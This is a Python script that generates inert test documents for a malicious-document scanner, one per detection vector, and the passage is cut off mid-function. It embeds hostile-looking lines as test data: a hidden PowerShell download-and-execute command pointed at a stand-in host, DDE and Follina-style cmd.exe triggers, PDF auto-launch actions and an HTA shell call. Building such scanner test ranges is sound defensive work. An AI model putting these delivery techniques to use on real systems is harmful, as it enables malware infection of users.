#!/usr/bin/env python3
"""
DocScan test range generator.

Creates BENIGN test documents, one per detection vector, so we can walk every
docscan vector (and a real vendor-family signature) end-to-end. Nothing here has
a working payload — macros only assign inert strings; URLs point to test hosts.

Run:  python3 gen_test_range.py [out_dir]   (default: ./range)
"""
import io, os, sys, struct, zipfile, zlib, base64

OUT = sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(__file__), "range")
os.makedirs(OUT, exist_ok=True)

TEST_URL = "http://malware-test.local:8080"   # benign test host, never resolved

# ---------- minimal OOXML (docx) ----------
CONTENT_TYPES = (
    '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
    '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
    '<Default Extension="xml" ContentType="application/xml"/>'
    '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
    '</Types>')
ROOT_RELS = (
    '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
    '</Relationships>')
DOC_XML = ('<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
           '<w:body><w:p><w:r><w:t>DocScan benign test document.</w:t></w:r></w:p></w:body></w:document>')

def write_docx(name, extra):
    """extra: dict of {zip_path: bytes}. Adds base OOXML parts + extras."""
    parts = {
        "[Content_Types].xml": CONTENT_TYPES.encode(),
        "_rels/.rels": ROOT_RELS.encode(),
        "word/document.xml": DOC_XML.encode(),
    }
    parts.update(extra)
    p = os.path.join(OUT, name)
    with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
        for path, data in parts.items():
            z.writestr(path, data)
    return p

def write_xlsx(name, sheet_cells, ddelink=None):
    """Minimal valid workbook: one sheet; optional external DDE link part."""
    SS = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
    ct = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
          '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
          '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
          '<Default Extension="xml" ContentType="application/xml"/>'
          '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
          '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
          + ('<Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/>' if ddelink else '')
          + '</Types>')
    root = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="%s/officeDocument" Target="xl/workbook.xml"/></Relationships>' % R)
    wb = ('<?xml version="1.0"?><workbook xmlns="%s" xmlns:r="%s"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>'
          + ('<externalReferences><externalReference r:id="rId2"/></externalReferences>' if ddelink else '')
          + '</workbook>') % (SS, R)
    wbrels = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
              '<Relationship Id="rId1" Type="%s/worksheet" Target="worksheets/sheet1.xml"/>' % R
              + ('<Relationship Id="rId2" Type="%s/externalLink" Target="externalLinks/externalLink1.xml"/>' % R if ddelink else '')
              + '</Relationships>')
    sheet = '<?xml version="1.0"?><worksheet xmlns="%s"><sheetData><row r="1">%s</row></sheetData></worksheet>' % (SS, sheet_cells)
    parts = {"[Content_Types].xml": ct, "_rels/.rels": root, "xl/workbook.xml": wb,
             "xl/_rels/workbook.xml.rels": wbrels, "xl/worksheets/sheet1.xml": sheet}
    if ddelink:
        parts["xl/externalLinks/externalLink1.xml"] = (
            '<?xml version="1.0"?><externalLink xmlns="%s">%s</externalLink>' % (SS, ddelink))
    with zipfile.ZipFile(os.path.join(OUT, name), "w", zipfile.ZIP_DEFLATED) as z:
        for path, data in parts.items():
            z.writestr(path, data.encode())

def rels(entries):
    """entries: list of (type_suffix, target, mode)."""
    body = ['<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">']
    for i, (typ, target, mode) in enumerate(entries, 1):
        m = ' TargetMode="%s"' % mode if mode else ''
        body.append('<Relationship Id="r%d" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/%s" Target="%s"%s/>' % (i, typ, target, m))
    body.append('</Relationships>')
    return "".join(body).encode()

# ---------- MS-OVBA (one uncompressed chunk) ----------
def ovba_container(text: bytes) -> bytes:
    n = len(text)
    assert n <= 4096
    header = ((n - 1) & 0x0FFF) | 0x3000   # sig=3, uncompressed (flag bit15=0)
    return b"\x01" + struct.pack("<H", header) + text

# ---------- minimal CFB (v3, 512-byte sectors) with one stream ----------
ENDOFCHAIN = 0xFFFFFFFE
FREESECT   = 0xFFFFFFFF
FATSECT    = 0xFFFFFFFD

def _dir_entry(name, obj_type, start, size):
    e = bytearray(128)
    nb = name.encode("utf-16-le") + b"\x00\x00"
    e[0:len(nb)] = nb
    struct.pack_into("<H", e, 64, len(nb))
    e[66] = obj_type
    e[67] = 1
    struct.pack_into("<i", e, 68, -1)
    struct.pack_into("<i", e, 72, -1)
    struct.pack_into("<i", e, 76, -1)
    struct.pack_into("<i", e, 116, start)
    struct.pack_into("<I", e, 120, size & 0xFFFFFFFF)
    return bytes(e)

def build_cfb(stream: bytes, name: str = "Module1") -> bytes:
    SEC = 512
    data = stream
    if len(data) < 4097:                       # >= mini cutoff -> big sectors
        data += b"\x00" * (4097 - len(data))
    if len(data) % SEC:
        data += b"\x00" * (SEC - len(data) % SEC)
    nsec = len(data) // SEC
    data_start = 2
    last = data_start + nsec - 1

    h = bytearray(512)
    h[0:8] = bytes([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1])
    struct.pack_into("<H", h, 24, 0x3E)
    struct.pack_into("<H", h, 26, 3)
    struct.pack_into("<H", h, 28, 0xFFFE)
    struct.pack_into("<H", h, 30, 9)     # 512-byte sectors
    struct.pack_into("<H", h, 32, 6)     # 64-byte mini sectors
    struct.pack_into("<I", h, 44, 1)     # num FAT sectors
    struct.pack_into("<i", h, 48, 1)     # first dir sector
    struct.pack_into("<I", h, 56, 4096)  # mini stream cutoff
    struct.pack_into("<i", h, 60, -2)    # first mini FAT = ENDOFCHAIN
    struct.pack_into("<i", h, 68, -2)    # first DIFAT = ENDOFCHAIN
    for i in range(109):
        struct.pack_into("<I", h, 76 + i * 4, 0 if i == 0 else FREESECT)

    fat = [FREESECT] * 128
    fat[0] = FATSECT
    fat[1] = ENDOFCHAIN
    for s in range(data_start, last):
        fat[s] = s + 1
    fat[last] = ENDOFCHAIN
    fatsec = b"".join(struct.pack("<I", x & 0xFFFFFFFF) for x in fat)

    dirsec = (_dir_entry("Root Entry", 5, -2, 0)
              + _dir_entry(name, 2, data_start, len(stream) if len(stream) >= 4097 else len(data))
              + bytes(128) + bytes(128))

    return bytes(h) + fatsec + dirsec + data

def vba_project(src_text: str) -> bytes:
    return build_cfb(ovba_container(src_text.encode("latin-1")))

# ---------- generators per vector ----------
def gen():
    created = []

    # 1. RTF \objupdate
    rtf = r"{\rtf1\ansi {\object\objupdate\objemb {\*\objdata 0105}}}"
    open(os.path.join(OUT, "rtf_objupdate.rtf"), "w").write(rtf)
    created.append("rtf_objupdate.rtf")

    # 1b. RTF DDE fields: plain DDEAUTO, and one split over groups / formatting / \'xx / \uN (Word reads both);
    #     a clean RTF with an ordinary HYPERLINK field and the words "\fldinst DDEAUTO" as escaped text
    open(os.path.join(OUT, "rtf_dde_auto.rtf"), "w").write(
        r'{\rtf1\ansi{\field{\*\fldinst DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k echo DocScan test"}{\fldrslt x}}}')
    created.append("rtf_dde_auto.rtf")
    open(os.path.join(OUT, "rtf_dde_split.rtf"), "w").write(
        r"{\rtf1\ansi{\field{\*\fldinst {\rtlch\insrsid1 D}{\insrsid2 D}\'45{AU}\u84?{O} c:\\\\windows\\\\system32\\\\cmd.exe"
        r' "/k echo DocScan test"{\*\datafield 0000ff}}{\fldrslt x}}}')
    created.append("rtf_dde_split.rtf")
    open(os.path.join(OUT, "rtf_fields_clean.rtf"), "w").write(
        r'{\rtf1\ansi{\field{\*\fldinst HYPERLINK "http://example.invalid/"}{\fldrslt link}} a manual about \\fldinst DDEAUTO}')
    created.append("rtf_fields_clean.rtf")

    # 2. PDF auto-JS (OpenAction + JavaScript + dangerous API)
    pdf = ("%%PDF-1.5\n1 0 obj<</OpenAction<</S/JavaScript/JS(this.exportDataObject\\({cName: '%s', nLaunch: 2}\\))>>>>endobj\n"
           "trailer<</Root 1 0 R>>\n%%%%EOF" % "invoice.pdf")
    open(os.path.join(OUT, "pdf_js_auto.pdf"), "w").write(pdf)
    created.append("pdf_js_auto.pdf")

    # 3. PDF /Launch
    pdf2 = "%PDF-1.5\n1 0 obj<</OpenAction<</S/Launch/F(cmd.exe)>>>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF"   # not %-formatted: a literal %%EOF
    open(os.path.join(OUT, "pdf_launch.pdf"), "w").write(pdf2)
    created.append("pdf_launch.pdf")

    # 3b. PDF objects that are only visible decoded (the module decodes streams / object streams):
    #     JS in a stream [ASCII85 + Flate] reached by reference; JS dict packed in a compressed object stream;
    #     /Launch with /Win /F /P; an embedded program (MZ/PE header only) named by its file specification
    def pdf_doc(objs, root=1):
        b = b"%PDF-1.7\n"
        for num, body in objs:
            b += b"%d 0 obj\n" % num + body + b"\nendobj\n"
        return b + b"trailer\n<</Root %d 0 R>>\n%%%%EOF\n" % root

    def pdf_stream(d, data, filters=b"/FlateDecode"):
        if filters == b"/FlateDecode":
            data = zlib.compress(data)
        elif filters == b"[/ASCII85Decode/FlateDecode]":
            data = base64.a85encode(zlib.compress(data)) + b"~>"
        return b"<<" + d + b"/Filter" + filters + b"/Length %d>>\nstream\n" % len(data) + data + b"\nendstream"

    js = b"var n = 'invoice.pdf'; this.exportDataObject({cName: n, nLaunch: 2});"
    open(os.path.join(OUT, "pdf_js_stream.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/OpenAction 2 0 R>>"), (2, b"<</S/JavaScript/JS 3 0 R>>"),
        (3, pdf_stream(b"", js, b"[/ASCII85Decode/FlateDecode]"))]))
    created.append("pdf_js_stream.pdf")
    # a form link button (app.launchURL) in a compressed stream: ordinary form JS -> MEDIUM, not HIGH
    link = ("app.launchURL('%s/help', true);" % TEST_URL).encode()
    open(os.path.join(OUT, "pdf_js_link.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/Pages 2 0 R>>"), (2, b"<</Type/Pages/Kids[3 0 R]/Count 1>>"),
        (3, b"<</Type/Page/Parent 2 0 R/Annots[4 0 R]>>"), (4, b"<</Type/Annot/Subtype/Widget/A 5 0 R>>"),
        (5, b"<</S/JavaScript/JS 6 0 R>>"), (6, pdf_stream(b"", link))]))
    created.append("pdf_js_link.pdf")
    packed = b"<</S/JavaScript/JS(app.alert\\('DocScan test'\\);)>>"
    hdr = b"5 0 "
    open(os.path.join(OUT, "pdf_js_objstm.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/OpenAction 5 0 R>>"),
        (4, pdf_stream(b"/Type/ObjStm/N 1/First %d" % len(hdr), hdr + packed))]))
    created.append("pdf_js_objstm.pdf")
    open(os.path.join(OUT, "pdf_launch_win.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/OpenAction<</S/Launch/Win<</F(cmd.exe)/P(/c echo DocScan test)>>>>>>")]))
    created.append("pdf_launch_win.pdf")
    mz = b"MZ" + b"\0" * 58 + b"\x40\0\0\0" + b"PE\0\0" + b"\0" * 200
    open(os.path.join(OUT, "pdf_embedded_exe.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/Names<</EmbeddedFiles<</Names[(a) 2 0 R]>>>>>>"),
        (2, b"<</Type/Filespec/F(invoice.exe)/UF(invoice.exe)/EF<</F 3 0 R>>>>"),
        (3, pdf_stream(b"/Type/EmbeddedFile", mz))]))
    created.append("pdf_embedded_exe.pdf")

    # 3c. XFA form with a <script> (JavaScript in the XML, no /JS); JS in LZW and RunLength streams;
    #     a clean PDF with a /URI link (a link alone is no finding)
    def lzw(data):  # PDF LZWDecode, EarlyChange 1
        table = {bytes([i]): i for i in range(256)}
        nxt, width, out_bits, w = 258, 9, [], b""
        def put(code):
            out_bits.append((code, width))
        put(256)
        for c in data:
            wc = w + bytes([c])
            if wc in table:
                w = wc
                continue
            put(table[w])
            table[wc] = nxt
            nxt += 1
            if nxt + 1 >= (1 << width) and width < 12:
                width += 1
            w = bytes([c])
        if w:
            put(table[w])
        put(257)
        acc = bits = 0
        res = bytearray()
        for code, wd in out_bits:
            acc = acc << wd | code
            bits += wd
            while bits >= 8:
                bits -= 8
                res.append(acc >> bits & 0xFF)
        if bits:
            res.append(acc << (8 - bits) & 0xFF)
        return bytes(res)

    def rle(data):
        out = bytearray()
        for i in range(0, len(data), 128):
            chunk = data[i:i + 128]
            out += bytes([len(chunk) - 1]) + chunk
        return bytes(out) + b"\x80"

    def raw_stream(d, data, filt):
        return b"<<" + d + b"/Filter" + filt + b"/Length %d>>\nstream\n" % len(data) + data + b"\nendstream"

    xfa = ('<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template><subform><event activity="initialize">'
           '<script contentType="application/x-javascript">this.exportDataObject({cName: &quot;%s&quot;, nLaunch: 2});</script>'
           '</event></subform></template></xdp:xdp>' % "invoice.pdf").encode()
    open(os.path.join(OUT, "pdf_xfa_js.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/AcroForm 2 0 R>>"), (2, b"<</Fields[]/XFA 3 0 R>>"),
        (3, pdf_stream(b"", xfa))]))
    created.append("pdf_xfa_js.pdf")
    open(os.path.join(OUT, "pdf_js_lzw.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/OpenAction 2 0 R/Names<</JavaScript<</Names[(b) 4 0 R]>>>>>>"),
        (2, b"<</S/JavaScript/JS 3 0 R>>"),
        (3, raw_stream(b"", lzw(b"this.exportDataObject({cName: 'DocScan test', nLaunch: 2});" * 3), b"/LZWDecode")),
        (4, b"<</S/JavaScript/JS 5 0 R>>"),
        (5, raw_stream(b"", rle(b"app.alert('DocScan RunLength test');"), b"/RunLengthDecode"))]))
    created.append("pdf_js_lzw.pdf")
    open(os.path.join(OUT, "pdf_uri_clean.pdf"), "wb").write(pdf_doc([
        (1, b"<</Type/Catalog/Pages 2 0 R>>"), (2, b"<</Type/Pages/Kids[3 0 R]/Count 1>>"),
        (3, b"<</Type/Page/Parent 2 0 R/Annots[4 0 R]>>"),
        (4, b"<</Type/Annot/Subtype/Link/A<</S/URI/URI(https://example.invalid/docs)>>>>")]))
    created.append("pdf_uri_clean.pdf")

    # 4. Remote Template (settings.xml.rels external attachedTemplate)
    write_docx("remote_template.docx", {
        "word/_rels/settings.xml.rels": rels([("attachedTemplate", TEST_URL + "/t.dotx", "External")]),
        "word/settings.xml": b'<?xml version="1.0"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>',
    })
    created.append("remote_template.docx")

    # 5. Follina / protocol handler (ms-msdt:)
    write_docx("protocol_handler.docx", {
        "word/_rels/document.xml.rels": rels([("oleObject", "ms-msdt:/id PCWDiagnostic /skip force /param TEST", "External")]),
    })
    created.append("protocol_handler.docx")

    # 6. DDEAUTO in document.xml
    dde_doc = ('<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
               '<w:body><w:p><w:fldSimple w:instr=" DDEAUTO c:\\\\Windows\\\\System32\\\\notepad.exe TEST "/></w:p></w:body></w:document>')
    write_docx("dde_auto.docx", {"word/document.xml": dde_doc.encode()})
    created.append("dde_auto.docx")

    # 6b. DDE (not AUTO) with a command -> needs the user to accept the update prompt
    dde_link = dde_doc.replace(" DDEAUTO c:", " DDE c:").replace("notepad.exe TEST", "cmd.exe /c notepad.exe TEST")
    write_docx("dde_link.docx", {"word/document.xml": dde_link.encode()})
    created.append("dde_link.docx")

    # 6c. DDEAUTO split over two <w:instrText> runs (evades a plain string search)
    W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
    split = ('<?xml version="1.0"?><w:document %s><w:body><w:p>'
             '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
             '<w:r><w:instrText xml:space="preserve"> DDE</w:instrText></w:r>'
             '<w:r><w:instrText xml:space="preserve">AUTO c:\\Windows\\System32\\cmd.exe "/c notepad.exe" </w:instrText></w:r>'
             '<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>TEST</w:t></w:r>'
             '<w:r><w:fldChar w:fldCharType="end"/></w:r>'
             '</w:p></w:body></w:document>') % W
    write_docx("dde_split.docx", {"word/document.xml": split.encode()})
    created.append("dde_split.docx")

    # 6d/6e. Excel DDE: a formula cmd|'..'!A0, and an external <ddeLink>
    write_xlsx("excel_dde_formula.xlsx",
               sheet_cells='<c r="A1"><f>cmd|\' /C notepad.exe\'!A0</f><v>0</v></c>')
    created.append("excel_dde_formula.xlsx")
    write_xlsx("excel_ddelink.xlsx", sheet_cells='<c r="A1"><v>1</v></c>',
               ddelink='<ddeLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
                       'ddeService="cmd" ddeTopic="/c notepad.exe"><ddeItems>'
                       '<ddeItem name="A0" advise="1"/></ddeItems></ddeLink>')
    created.append("excel_ddelink.xlsx")

    # 7. External OLE (MEDIUM)
    write_docx("external_ole.docx", {
        "word/_rels/document.xml.rels": rels([("oleObject", TEST_URL + "/o.bin", "External")]),
    })
    created.append("external_ole.docx")

    # 8. Embedded PE (MZ..PE stub inside embeddings/oleObject1.bin)
    mz = bytearray(0x100)
    mz[0:2] = b"MZ"
    struct.pack_into("<I", mz, 0x3C, 0x80)        # e_lfanew
    mz[0x80:0x84] = b"PE\x00\x00"
    write_docx("embedded_pe.docx", {"word/embeddings/oleObject1.bin": bytes(mz)})
    created.append("embedded_pe.docx")

    # 9. Embedded LNK (LNK signature inside embeddings/oleObject1.bin)
    lnk_sig = bytes([0x4C,0,0,0,0x01,0x14,0x02,0,0,0,0,0,0xC0,0,0,0,0,0,0,0x46])
    write_docx("embedded_lnk.docx", {"word/embeddings/oleObject1.bin": lnk_sig + bytes(64)})
    created.append("embedded_lnk.docx")

    # 10. Malicious LNK (lolbin + url args + obfuscation)
    open(os.path.join(OUT, "lnk_lolbin.lnk"), "wb").write(build_lnk(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString('%s/a.ps1')" % TEST_URL))
    created.append("lnk_lolbin.lnk")

    # 10b. LNK that starts a program from a network share (DS_LNK_REMOTE_EXEC). Inert: the host is in the
    # reserved .invalid domain - it never resolves
    open(os.path.join(OUT, "lnk_remote_exec.lnk"), "wb").write(build_lnk(
        r"\\docscan-test.invalid\share\update.exe", ""))
    created.append("lnk_remote_exec.lnk")

    # 10c. the arguments padded with 3000 spaces (a phishing trick: the command sits past what the properties
    # dialog and a short buffer show) -> HIGH, the same as without the padding
    open(os.path.join(OUT, "lnk_padded_args.lnk"), "wb").write(build_lnk(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        " " * 3000 + "-WindowStyle Hidden -Command IEX (New-Object Net.WebClient).DownloadString('%s/a.ps1')" % TEST_URL))
    created.append("lnk_padded_args.lnk")

    # 11. Suspicious macro (benign body, inert strings)
    src1 = ('Attribute VB_Name = "Module1"\r\n'
            'Sub AutoOpen()\r\n'
            '    Dim s As String\r\n'
            '    s = "powershell"\r\n'
            '    s = "DownloadFile"\r\n'
            '    s = "CreateObject"\r\n'
            "    ' inert test - no execution\r\n"
            'End Sub\r\n')
    write_docx("macro_suspicious.docm", {"word/vbaProject.bin": vba_project(src1)})
    created.append("macro_suspicious.docm")

    # 12. Vendor-signature macro (triggers gen_macro_ShellExecute_action; inert)
    src2 = ('Attribute VB_Name = "Module1"\r\n'
            'Sub AutoOpen()\r\n'
            '    Dim t As String\r\n'
            '    t = "ShellExecute"\r\n'
            '    t = "GetObject"\r\n'
            '    t = "00A0C91F3880"\r\n'
            '    t = "C08AFD90"\r\n'
            "    ' inert test - no execution\r\n"
            'End Sub\r\n')
    write_docx("vendor_shellexec.docm", {"word/vbaProject.bin": vba_project(src2)})
    created.append("vendor_shellexec.docm")

    created += gen_objects()
    created += gen_vba_projects()
    created += gen_fp_regressions()
    created += gen_archives()
    created += gen_encrypted()

    return created

# ---------- embedded objects (step 4): inert, no exploit, no executable code ----------
def ole10native(label, path, payload):
    """OLE Package native data: flags, label, path, 0x0003, temp path, payload."""
    body = (struct.pack("<H", 2) + label.encode() + b"\x00" + path.encode() + b"\x00"
            + struct.pack("<H", 3) + struct.pack("<I", len(path) + 1) + path.encode() + b"\x00"
            + struct.pack("<I", len(payload)) + payload)
    return struct.pack("<I", len(body)) + body

def ole1_object(class_name, native):
    """RTF \\objdata: OLE1 object header (embedded) + native data, as hex."""
    cn = class_name.encode() + b"\x00"
    b = (struct.pack("<II", 0x0501, 2) + struct.pack("<I", len(cn)) + cn
         + struct.pack("<I", 0) + struct.pack("<I", 0) + struct.pack("<I", len(native)) + native)
    return b.hex()

def gen_objects():
    out = []
    # 13. Equation Editor 3.0 object in a docx (stream "Equation Native", no exploit bytes)
    write_docx("equation_ole.docx", {"word/embeddings/oleObject1.bin":
               build_cfb(b"\x1c\x00" + bytes(30), "Equation Native")})
    out.append("equation_ole.docx")
    # 14. OLE Package carrying a .vbs (content is a comment line)
    pkg = ole10native("invoice.vbs", r"C:\Temp\invoice.vbs", b"' docscan inert test\r\n")
    write_docx("package_script.docx", {"word/embeddings/oleObject1.bin":
               build_cfb(pkg, "\x01Ole10Native")})
    out.append("package_script.docx")
    # 15. ActiveX control (Shell.Explorer / WebBrowser CLSID) in a docx
    write_docx("activex_control.docx", {"word/activeX/activeX1.xml":
               b'<?xml version="1.0"?><ax:ocx ax:classid="{8856F961-340A-11D0-A96B-00C04FD705A2}" '
               b'ax:persistence="persistPropertyBag" xmlns:ax="http://schemas.microsoft.com/office/2006/activeX"/>'})
    out.append("activex_control.docx")
    # 16. altChunk: document.xml.rels -> afchunk.rtf (benign RTF)
    write_docx("altchunk.docx", {
        "word/_rels/document.xml.rels": (
            '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" '
            'Target="afchunk.rtf"/></Relationships>').encode(),
        "word/afchunk.rtf": b"{\\rtf1 DocScan altChunk test}"})
    out.append("altchunk.docx")
    # 17. Excel 4.0 macro sheet in an xlsm (no formulas)
    write_xlsx("xlm_macrosheet.xlsm", sheet_cells='<c r="A1"><v>1</v></c>')
    p = os.path.join(OUT, "xlm_macrosheet.xlsm")
    with zipfile.ZipFile(p, "a") as z:
        z.writestr("xl/macrosheets/sheet1.xml",
                   '<?xml version="1.0"?><xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"/>')
    out.append("xlm_macrosheet.xlsm")
    # 18. RTF with an Equation.3 object (header only)
    open(os.path.join(OUT, "equation.rtf"), "w").write(
        "{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata "
        + ole1_object("Equation.3", bytes(32)) + "}}}")
    out.append("equation.rtf")
    # 19. RTF with an OLE Package carrying a .vbs
    open(os.path.join(OUT, "package_script.rtf"), "w").write(
        "{\\rtf1{\\object\\objemb{\\*\\objclass Package}{\\*\\objdata "
        + ole1_object("Package", pkg[4:]) + "}}}")
    out.append("package_script.rtf")
    # 20. legacy .xls with an Excel 4.0 macro sheet (BIFF8 BOF + BOUNDSHEET type 1 + EOF)
    bof = struct.pack("<HH", 0x0809, 16) + struct.pack("<HHHHII", 0x0600, 0x0005, 0, 0, 0, 0)
    name = b"Macro1"
    bs_body = struct.pack("<IBB", 0, 0, 0x01) + bytes([len(name), 0]) + name
    bs = struct.pack("<HH", 0x0085, len(bs_body)) + bs_body
    eof = struct.pack("<HH", 0x000A, 0)
    open(os.path.join(OUT, "xlm_macrosheet.xls"), "wb").write(build_cfb(bof + bs + eof, "Workbook"))
    out.append("xlm_macrosheet.xls")

    # 20a. .xls with a very hidden Excel 4.0 macro sheet that has formulas (EXEC, CHAR & "...", HALT) and the
    #      built-in name Auto_Open: the module decodes the formulas for the objects report
    def biff(t, body):
        return struct.pack("<HH", t, len(body)) + body
    def frm(row, col, rgce):
        return biff(0x0006, struct.pack("<HHH", row, col, 0) + bytes(8) + struct.pack("<HI", 0, 0) +
                    struct.pack("<H", len(rgce)) + rgce)
    def pstr(t):
        return b"\x17" + bytes([len(t), 0]) + t
    cells = (frm(0, 0, pstr(b"cmd /c echo DocScan test") + b"\x42\x01" + struct.pack("<H", 110)) +       # EXEC
             frm(1, 0, b"\x1e" + struct.pack("<H", 65) + b"\x41" + struct.pack("<H", 111) + pstr(b"BC") + b"\x08") +
             frm(2, 0, b"\x42\x00" + struct.pack("<H", 54)))                                               # HALT()
    name_rec = biff(0x0018, struct.pack("<HBBHHHBBBB", 0x0020, 0, 1, 0, 0, 0, 0, 0, 0, 0) + b"\x00\x01")
    sheet_bof = struct.pack("<HH", 0x0809, 16) + struct.pack("<HHHHII", 0x0600, 0x0040, 0, 0, 0, 0)
    sname = b"Macro1"
    head_len = len(bof) + len(name_rec) + 4 + 8 + len(sname) + len(eof)
    bs2 = biff(0x0085, struct.pack("<IBB", head_len, 2, 0x01) + bytes([len(sname), 0]) + sname)
    wb = bof + name_rec + bs2 + eof + sheet_bof + cells + eof
    open(os.path.join(OUT, "xlm_formulas.xls"), "wb").write(build_cfb(wb, "Workbook"))
    out.append("xlm_formulas.xls")

    # 20b. DDE in legacy Office: a Word field 0x13 DDEAUTO ... 0x14 result 0x15 in the WordDocument text
    #      (FIB wIdent 0xA5EC, not encrypted); the same field as UTF-16 text; an Excel DDE link
    #      =cmd|'/c ...'!A0 = SUPBOOK with the virtual path "cmd" 0x03 "/c ..."; a clean .doc with a HYPERLINK field
    fib = b"\xec\xa5" + bytes(30)
    field = b'\x13 DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k echo DocScan test" \x14x\x15'
    open(os.path.join(OUT, "dde_auto.doc"), "wb").write(build_cfb(fib + b"text " + field + b" more", "WordDocument"))
    out.append("dde_auto.doc")
    wfield = '\x13 DDE "c:\\\\windows\\\\system32\\\\cmd.exe" "/c echo DocScan test" \x14x\x15'.encode("utf-16-le")
    open(os.path.join(OUT, "dde_link_utf16.doc"), "wb").write(build_cfb(fib + "text ".encode("utf-16-le") + wfield, "WordDocument"))
    out.append("dde_link_utf16.doc")
    vp = b"cmd\x03/c echo DocScan test"
    sb_body = struct.pack("<HH", 1, len(vp)) + b"\x00" + vp
    sb = struct.pack("<HH", 0x01AE, len(sb_body)) + sb_body
    open(os.path.join(OUT, "excel_dde.xls"), "wb").write(build_cfb(bof + sb + eof, "Workbook"))
    out.append("excel_dde.xls")
    hl = b'\x13 HYPERLINK "http://example.invalid/" \x14link\x15'
    open(os.path.join(OUT, "fields_clean.doc"), "wb").write(build_cfb(fib + b"text " + hl, "WordDocument"))
    out.append("fields_clean.doc")

    # 20c. OneNote sections (.one): the section GUID, a file name as a UTF-16 string, a FileDataStoreObject
    #      (guidHeader, cbLength u64, unused u32, reserved u64, data, guidFooter) with an HTA script; a clean one
    #      with an image
    one_hdr = bytes.fromhex("e4525c7b8cd8a74daeb15378d02996d3")
    fds_hdr = bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac")
    fds_ftr = bytes.fromhex("22a7fb71790f0b4abb13899256426b24")

    def one_section(name, data):
        return (one_hdr + bytes(64) + name.encode("utf-16-le") + b"\0\0" + bytes(16) +
                fds_hdr + struct.pack("<QIQ", len(data), 0, 0) + data + fds_ftr + bytes(32))
    hta = (b'<html><head><hta:application id="x"/><script language="VBScript">'
           b'CreateObject("WScript.Shell").Run "cmd /c echo DocScan test"</script></head></html>')
    open(os.path.join(OUT, "onenote_hta.one"), "wb").write(one_section("invoice.hta", hta))
    out.append("onenote_hta.one")
    png = b"\x89PNG\r\n\x1a\n" + bytes(64)
    open(os.path.join(OUT, "onenote_clean.one"), "wb").write(one_section("photo.png", png))
    out.append("onenote_clean.one")
    return out

# ---------- VBA projects shaped like real Excel ones (false-positive regression) ----------
# A real VBA project: one stream per module = [compiled p-code][MS-OVBA source], plus
# _VBA_PROJECT whose identifier table names every procedure ever compiled (Office does
# not clean it when a macro is deleted). The macro bodies come from real business
# workbooks that raised false alerts (PivotTable refresh, no network / shell / files);
# paths, user and author names are left out.

def build_cfb_multi(streams):
    """Minimal CFB v3 with several streams [(name, bytes)]; each stream >= 4097 bytes
    (no mini stream). Directory: Root -> first stream, each stream -> next as right sibling."""
    SEC = 512
    ents = [("Root Entry", 5, b"")] + [(n, 2, d) for n, d in streams]
    ndir = (len(ents) + 3) // 4
    fat = [FREESECT] * 128
    fat[0] = FATSECT
    for i in range(ndir):
        fat[1 + i] = (2 + i) if i < ndir - 1 else ENDOFCHAIN
    sec = 1 + ndir
    body, dirs = b"", b""
